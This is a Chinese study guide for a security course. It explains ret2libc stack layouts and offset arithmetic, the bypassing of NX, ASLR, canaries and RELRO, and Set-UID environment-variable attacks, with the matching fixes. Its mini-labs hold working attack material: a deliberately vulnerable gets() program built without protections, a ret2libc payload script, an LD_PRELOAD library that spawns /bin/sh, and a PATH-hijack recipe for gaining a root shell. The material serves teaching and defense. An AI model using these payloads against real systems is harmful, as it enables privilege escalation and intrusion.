# 盲区补强：ret2libc、ASLR/DEP/Canary 与环境变量攻击

> 为什么单独讲：12 个实验报告里没有 lab09，也没有 ret2libc 实测；环境变量攻击也只在 lab11 的 Set-UID/TOCTOU 中间接出现。但老师复习重点把“软件缺陷防御与 ret2libc”列为重头。这里按“原理—公式—动手—答辩”四步补齐。

---

# 一、先记结论（必须脱口而出）

1. **ret2libc = 代码复用**：栈不可执行（NX）时，不注入新 Shellcode，而是把返回地址改成 libc 里的 `system`，把 `"/bin/sh"` 当作参数，获得 shell。
2. **32 位 ret2libc 栈布局**：`padding + system + exit + binsh`。64 位：`padding + pop rdi; ret + binsh + [ret 对齐] + system + exit`。
3. **NX 防“栈上代码执行”，不防“跳到 libc 已有代码”**；ASLR 随机化基址，PIE 随机化程序本身、Canary 检测栈溢出、RELRO 保护 GOT。
4. **环境变量攻击的核心**：Set-UID 程序继承了攻击者可控的环境；程序或其调用的库/外部命令信任了某个环境变量（PATH、LD_PRELOAD、LD_LIBRARY_PATH、LOCPATH/GCONV_PATH、程序自己 getenv 的变量）。
5. **根本修复**：不信任环境（`secure_getenv`、清除/重建环境）、绝对路径、最小权限（`seteuid(getuid())`）、禁用危险的动态链接器变量、避免 `system/popen`、尽早检查返回值。

---

# 二、ret2libc：从“会背”到“会算”

## 2.1 背景：为什么不能用栈上 Shellcode？

- 经典栈溢出：把 Shellcode 放栈上，覆盖 RET 指向它。
- **NX/DEP**：把栈/数据段标记为不可执行；CPU 执行栈上字节会 SIGSEGV。
- **ret2libc**：不执行栈上代码，改为让函数 `ret` 到 libc 里已经可执行的函数（如 `system()`），并用栈上的数据构造它的参数。它属于 **ROP（Return-Oriented Programming）** 的最简单形式。
- 为什么攻击能成功：程序本身需要调用 libc（`strcpy`、`printf` 等），libc 一定被映射；调用 `system` 合法。**它依赖“知道 libc 基址/函数地址”**（ASLR 关闭或已泄露）。

## 2.2 32 位：公式与栈布局

函数返回时 `ret` 弹出一条地址给 EIP，`esp` 指向它上面的位置。要让 `system` 得到 `/bin/sh` 参数，布局：

```
[ buffer + padding ]  ← 覆盖到 saved EBP 和 RET 前面
[ system 的地址   ]  ← ret 跳到 system
[ exit 的地址     ]  ← system 的返回地址（system 返回后回 exit，干净退出）
[ binsh 的地址    ]  ← system 的参数（32 位 cdecl：第一个参数在 esp+4）
```

**offset 还是 `EBP − buf + 4`**：覆盖 EIP 的字节数。payload = `b"A"*offset + p32(system) + p32(exit) + p32(binsh)`。

注意：
- 32 位参数通过**栈**传递；`system` 入口时它的返回地址是 `exit`，参数是 `binsh`。
- `exit` 的地址也可用 `_exit`/`exit` 或任意合法返回地址；`exit` 结束后堆栈可能不干净，但已经拿到 shell/执行完，通常不影响考试。
- `/bin/sh` 地址需在 libc 中搜索；也可找 `"/bin/sh"` 字符串的地址。
- 小端序 `p32`；地址不能含 `\x0a` 等坏字符时，可用替代函数/gadget、调整函数（如 `gets`→`system`）。

### 例题（报告盲区公式题）
缓冲区起始 `buf=0xffffd4f0`，`ebp=0xffffd588`，libc 中 `system=0xf7d94940`、`exit=0xf7d8d8c0`、`/bin/sh=0xf7eb982b`。
`offset = 0xffffd588 − 0xffffd4f0 + 4 = 0x98 + 4 = 0x9C = 156`。
payload = `b"A"*156 + p32(0xf7d94940) + p32(0xf7d8d8c0) + p32(0xf7eb982b)`。
（报告 `05` 里同一组地址的题，务必自己算一遍。）

## 2.3 64 位：为什么多一条 `pop rdi; ret`

64 位 System V ABI：前六个整型参数通过 **rdi, rsi, rdx, rcx, r8, r9** 传递，不再从栈里直接拿第一个参数。因此 `system("/bin/sh")` 前要先：
1. 让 `rdi` = `binsh`；
2. 跳 `system`。

用 libc 里的 gadget：`pop rdi; ret`。

```
[ padding to RET ]
[ pop rdi; ret   ]   ← gadget
[ binsh 地址     ]   ← 被 pop 到 rdi
[ system 地址    ]   ← ret 跳到 system（此时 rdi=/bin/sh）
[ exit 地址      ]   ← system 的返回地址
```

**注意栈对齐**：x86-64 调用约定要求 `rsp` 在 `call` 前 16 字节对齐；`system()` 内部可能用 `movaps`。有时需要在 `system` 前加一个单独的 `ret` gadget 作为“对齐垫片”：
`... + pop_rdi + binsh + ret + system + exit`。实际以 GDB 报错（`movaps` 段错误）为准；考试中可写“必要时加 `ret` 对齐”。

**64 位 offset**：`offset = (R−B)+8`（saved RBP 8 字节）；或同 32 位但返回地址槽 8 字节。  
**找不到 pop rdi**：可用 `ret2csu`/其他 gadget，或使用 libc 内 gadget；考试通常给 `pop rdi; ret`。

## 2.4 地址从哪来？GDB 与 libc 命令清单

```bash
# 1. 找保护/架构
file ./vuln
checksec --file=./vuln
ldd ./vuln

# 2. 关闭 ASLR（32 位）
sudo sysctl -w kernel.randomize_va_space=0
# 或单次运行：setarch i386 -R ./vuln

# 3. GDB
gdb -q ./vuln
(gdb) start
(gdb) p/x &system
(gdb) p/x &exit
(gdb) find &system, +999999, "/bin/sh"   # 输出多个地址，取 libc 内的一个
(gdb) info proc mappings                  # libc 基址
(gdb) p/x $ebp
(gdb) p/x &buf
```

- `system` 地址 = `libc_base + libc_system_offset`；偏移用 `readelf -s libc.so.6 | grep ' system@@'` 或 `nm -D`。
- `binsh` 地址 = `libc_base + offset_of_binsh`（`strings -a -t x libc.so.6 | grep '/bin/sh'`）。
- **PIE**：程序本身代码地址会随机化；用 `p &main` 或读取 GOT/PLT 泄露；考试中若给固定地址，按给定做。
- **ASLR 开启**：每次运行 libc 基址变化。需要先泄露 libc 地址（如 `puts@plt(puts@got)`），再算基址；考试可能只考“关闭 ASLR 下的构造”。  
  使用 pwntools：`p32`/`p64`、`ELF('./libc').symbols['system']`、`ROP`/`ret2libc`；但先手算。

## 2.5 保护与绕过速查

| 保护 | 机制 | 能防什么 | 绕过/注意 |
|---|---|---|---|
| Stack Canary | 函数入口放随机值（最低字节 0），返回前比较 | 检测覆盖返回地址 | 泄露/爆破（fork 下可重复）；覆盖 GOT/非返回地址目标 |
| NX/DEP | 栈/数据段不可执行 | 栈上 Shellcode | ret2libc/ROP |
| ASLR | 随机化栈、libc、堆、PIE 等 | 硬编码地址 | 泄露后算基址；fork 继承；暴力破解（32 位） |
| PIE | 程序代码基址随机化 | 固定 PLT/程序地址 | 泄露 PIE 基址；部分低 12 位固定 |
| RELRO | 保护 GOT（Partial/Full） | 改写 GOT 劫持 | Partial：延迟绑定 GOT 可写；Full：需要其他目标 |
| FORTIFY_SOURCE | 编译/运行检查 | 一些危险函数调用 | 不是万能；只保护特定函数/路径 |

**checksec 五项**：Arch、RELRO、STACK CANARY、NX、PIE。  
**"为什么 ASLR 可以暴力破解"**：32 位地址熵低；fork 服务器子进程继承父进程地址空间；失败一次不崩溃父进程就可重试。**"为什么 ret2libc 能绕过 NX"**：它执行的是已有的 libc 代码，不是栈上的数据。

## 2.6 自建 mini-lab（按做一次，胜过背十遍）

```c
// vuln.c
#include <stdio.h>
#include <string.h>
#include <unistd.h>
void vulnerable() {
    char buf[64];
    gets(buf);              // 危险函数：无边界检查
    puts("done");
}
int main() { setvbuf(stdout,NULL,_IONBF,0); vulnerable(); return 0; }
```

编译：
```bash
gcc -m32 -fno-stack-protector -no-pie -Wl,-z,relro -o vuln vuln.c
# 若提示缺少 32 位库：sudo apt install gcc-multilib
sudo chown root:root vuln      # 若要 Set-UID 测试
sudo chmod 4755 vuln
```
**做实验时先确认**：`file vuln` 32-bit、`checksec` 的 NX=on、PIE=no、Canary=no；`sudo sysctl -w kernel.randomize_va_space=0`。
`gdb` 取 `&system`、`&exit`、`/bin/sh`、ebp/buf；算 offset。Python 构造：
```python
from pwn import *
system=0xf7d94940; exit_=0xf7d8d8c0; binsh=0xf7eb982b
payload=b'A'*156 + p32(system) + p32(exit_) + p32(binsh)
open('badfile','wb').write(payload)
```
运行 `./vuln < badfile`。看到 shell 即成功。再把 `system` 地址改一个字节，观察 crash/失败原因。

**自检问题**（答不出不要继续）：
1. 为什么 `ret` 到 `system` 时，栈上的下一个是 `exit`？
2. 为什么 `/bin/sh` 放在 `exit` 后面？
3. 为什么 64 位要 `pop rdi; ret`？能不能用 `int 0x80` 的 64 位 shellcode 代替？
4. 如果 NX 关闭但 ASLR 开启，攻击难点从“栈不可执行”变成什么？
5. 如果没有 `system`，能否用 `execve`/`mprotect`/ROP？怎么串？

---

# 三、环境变量攻击与 Set-UID

## 3.1 Set-UID 机制（先分清 UID）

- 文件属主 root + 权限 `4755`（setuid 位）：普通用户执行时，**真实 UID (RUID)=用户，有效 UID (EUID)=文件属主(root)**。内核通过 EUID 做权限检查，因此程序能以 root 身份执行。
- setgid 类似（EGID）；`saved set-user-ID` 可在 `seteuid` 切换时保留 root。
- 安全原则：程序若不需要 root，尽早 `seteuid(getuid())` 放弃；不要以 root 启动 shell/执行外部程序。
- lab11 的 `vulp.c` 是 setuid root 的真实例子：`access()` 按 RUID 检查、`fopen()` 按 EUID 打开 —— 同一程序中权限检查与实际操作的差异造成 TOCTOU。

## 3.2 四类攻击向量（答题框架）

| 向量 | 被信任的环境变量 | 典型场景 | 攻击 | 为什么危险 |
|---|---|---|---|---|
| 动态链接器 | `LD_PRELOAD`、`LD_LIBRARY_PATH`、`LD_AUDIT` | 程序启动时动态加载库 | 自定义共享库覆盖 `sleep`/`strcmp` 等函数 | 攻击者代码在 root 进程内运行 |
| 外部程序 | `PATH` | 程序调用 `system("ls")`/`popen`/`execvp("ls")` | 在 PATH 前放恶意的 `ls` | setuid 进程的 EUID 传给子进程 |
| 外部库/语言环境 | `LOCPATH`、`GCONV_PATH`、`LANG`、`LC_ALL`、`TZDIR` 等 | setuid 程序使用 locale/字符集转换/时区 | 恶意 locale/字符集加载执行 | glibc 在部分路径不忽略环境 |
| 应用代码 | 程序自定义的 `getenv("VAR")` | 把环境变量当作函数指针/路径/文件/配置/可执行程序 | 越权执行/修改行为 | `getenv` 的值不可信，程序没有 secure_getenv |

> 经典 SEED “Environment Variable and Set-UID” 实验的 `vuln` 程序通常调用 `system("ls -l")`、`sleep` 等。  
> **考试答法**：先写“Set-UID 程序继承环境变量 → 程序信任了不可信环境 → 造成 root 上下文中的任意代码执行”，再列四类。

## 3.3 每类的机制细节

### (1) LD_PRELOAD / 动态链接器
- `LD_PRELOAD=/tmp/evil.so ./vuln`：动态链接器先加载 `evil.so`；若 `evil.so` 定义了 `sleep`，程序调用 `sleep()` 就会被劫持。
- 编译库：
```c
// evil.c
#include <stdlib.h>
int sleep(int s) { system("/bin/sh"); return 0; }
```
```bash
gcc -shared -fPIC -o evil.so evil.c
LD_PRELOAD=./evil.so ./vuln
```
- 对 **setuid** 程序，glibc 的动态链接器检测到 `AT_SECURE`（真实 UID ≠ 有效 UID 等）会忽略 `LD_PRELOAD`/`LD_LIBRARY_PATH` 等（安全模式）；普通用户对真实 setuid 程序的 LD_PRELOAD 通常失败。但如果程序自己清掉/设置这些变量，或运行在 `user namespace`/特殊环境，或 `/etc/ld.so.preload` 被写（需要 root），另说。**考试按“安全执行模式下被忽略；程序自身信任的环境仍可攻击”**。
- `LD_LIBRARY_PATH` 可让程序加载攻击者目录下的 `libc.so.6`/同名库；setuid 下同样受 `AT_SECURE` 限制。不要与 `LD_PRELOAD` 混为“能攻击一切 setuid”。

### (2) PATH 劫持
- `system("ls -l")` 内部 `/bin/sh -c "ls -l"`，shell 通过 `PATH` 查找 `ls`；若 `PATH=/tmp/evil:$PATH` 且 `/tmp/evil/ls` 存在，则先执行恶意 `ls`。
- 攻击者可在 `/tmp/evil/ls` 放 `system("/bin/sh")` 的 setuid 继承程序；由于 `vuln` 的 EUID=0，子进程也带 root；报告/经典实验可在 `/tmp` 得到 root shell。**注意**：不同 shell/系统对 setuid 的 bash/dash 可能主动 drop euid（`bash -p` 才保留）；实验环境不同结果可能不同；考试按经典机制答，并加一句“实际以 shell 行为/环境为准”。
- 修复：用绝对路径 `/bin/ls`，或 `execve("/bin/ls", ..., 受控env)`，不调用 `system` 的外部命令；不要把当前目录/PATH 加到 root 路径。

### (3) 外部库/语言环境变量
- `GCONV_PATH`：glibc 的字符集转换模块路径；若 setuid 程序触发 iconv/字符转换、且未在安全模式清理，可配合 `gconv-modules`/`.so` 加载攻击者代码。报告 lab11 未涉及，但课程“环境变量攻击”常列。
- `LOCPATH`：locale 文件路径；`LANG`/`LC_ALL` 选择特定 locale；恶意 locale 可让 glibc 加载攻击者的数据/代码。  
- 防御：`setlocale` 前清 `LOCPATH`，用安全执行模式自动忽略；`secure_getenv` 返回 NULL；设置 `LANG=C`、`LC_ALL=C`；不要在 setuid 程序中加载不可信 locale。
- 考试如果只要求“四类”，写动态链接器、外部程序、外部库、应用代码，并各举一个变量即可。

### (4) 应用自身的 getenv / 函数指针
- 若程序：
```c
void (*f)(void) = dlsym(..., getenv("MYFUNC"));  // 或把变量当下一条命令/路径
```
或把 `getenv("VAR")` 的字符串当路径执行、拼接 SQL/命令、决定加载哪个配置文件 → 攻击者完全控制环境变量，就可能以 root 执行。
- 防御：`secure_getenv("VAR")`（若 AT_SECURE，则返回 NULL）；白名单、默认值、绝对路径、拒绝用户可控路径/函数。

## 3.4 secure_getenv / AT_SECURE

- `getenv("LD_PRELOAD")` 在 setuid 程序的代码里仍能读到用户设置的值（变量本身还在），但 **动态链接器**会忽略它。
- `secure_getenv()` 是 glibc 提供的接口：若进程处于安全执行模式（AT_SECURE；如 setuid/setgid、capabilities），返回 NULL；普通程序等价 getenv。
- 最佳实践：在 setuid/特权程序中用 `secure_getenv`，而不是 getenv；或 `clearenv()` 后自己设置最小环境；在 main 开头放弃特权。

## 3.5 环境变量攻击 mini-lab（写一次就懂）

1. 写 `vuln.c` 调用 `system("ls -l")`，编译并 `sudo chown root:root vuln; sudo chmod 4755 vuln`。
2. `mkdir /tmp/evil`；写 `evil_ls.c` 中 `system("/bin/sh")` 或 `system("id > /tmp/rooted")`，编译为 `/tmp/evil/ls`。
3. 运行：`PATH=/tmp/evil:$PATH ./vuln`；观察 `/tmp/rooted` 是否由 root 写入。
4. 修复：源码改成 `system("/bin/ls -l")` 或 `execl("/bin/ls","ls","-l",NULL)`；再用同样攻击，失败；重编译、重设 setuid 位后再测。
5. 把 `PATH` 攻击换成 `LD_PRELOAD=./evil.so ./vuln`：观察 setuid 下 `AT_SECURE` 使其失效；再对非 setuid 版本测试，理解区别。
6. 在 GDB/代码中打印 `getenv("PATH")` 与 `secure_getenv("PATH")`，验证 AT_SECURE 返回值差异。

## 3.6 作业答辩/考卷模板（两个核心题）

### 题：Set-UID 程序为什么不能信任环境变量？如何防？
**答案框架**：Set-UID 程序以文件属主的 EUID 运行（如 root），但**环境变量由调用者控制**；一旦程序/库/子进程使用了 `PATH`、`LD_PRELOAD`、`LD_LIBRARY_PATH`、`LOCPATH`、`GCONV_PATH` 或 `getenv` 的自定义变量，攻击者可以把执行流重定向到自己的代码/程序，从而在 root 上下文中执行。防：尽早 `seteuid(getuid())`；用 `secure_getenv`/`clearenv`/受控环境；绝对路径/禁止 `system`；用 `execve` 传入受控 envp；动态链接器安全模式（AT_SECURE）自动忽略 LD_*，但不能依赖；最小权限、代码审计。

### 题：为什么 `ret2libc` 是 NX 防护的绕过？ASLR 如何影响它？
**答案框架**：NX 让栈/数据段不可执行，但 libc 是已映射的可执行代码；把 RET 改到 `system`，用栈上 `"/bin/sh"` 当参数，就能复用已有代码，无需执行栈上注入的 Shellcode。ASLR 随机化 libc 基址，使硬编码的 `system`/`binsh` 地址失效；需要泄露（如 puts@plt 泄露 GOT）或关闭 ASLR/暴力猜测（32 位、fork 继承），PIE 还会随机化程序基址。

---

## 四、其他报告未覆盖但提纲要求的知识点（用 PPT 补齐）

1. **第 1 章攻击模型**：五步法（情报收集→扫描探测→获取权限→维持访问→痕迹清除）、Attack Lifecycle 8 阶段、Kill Chain 7 阶段、ATT&CK 战术/技术；分类 6 标准（互斥、完备、非二义、可重复、可接受、实用）与四类（物理/主动/被动/中间人）。
2. **IP 欺骗/盲猜 ISN**：伪造源 IP 后收不到 SYN+ACK，需猜服务器 ISN；现代 ISN 随机化与 SYN cookie 提高难度；入口/出口过滤（BCP 38）、加密、禁用 rsh/rlogin。
3. **九种提权路径**（按课程速记）：内核漏洞、Sudo 配置错误、SUID/SGID、PATH 劫持、Cron 劫持、关键文件可写、Docker 组、NFS 配置不当（no_root_squash）、MySQL UDF。永恒之蓝（SMB/445）是远程初始访问/系统漏洞利用，可以作为“获取初始 shell”的例子，但不占九种路径之一；后渗透：凭证、持久化（cron/authorized_keys/motd）、清痕。
4. **DNS 防御体系**：bailiwick、源端口+txid 随机化、DNSSEC（DNSKEY/RRSIG/DS，签名不加密）、DoH/DoT、HTTPS/HSTS、限制递归/开放解析、0x20、DNS cookie。
5. **口令攻击**：在线/离线、暴力/字典/撞库/彩虹表/嗅探/键盘记录/钓鱼/重放；防御：加盐慢哈希、口令策略、MFA、HTTPS/SSH、禁止明文传输。

> 以上内容在 01/04 讲义、02/03 章 PPT 中有系统讲解；这里的清单用于“回 PPT 补齐”，不要把时间全花在实验报告的细枝末节上。
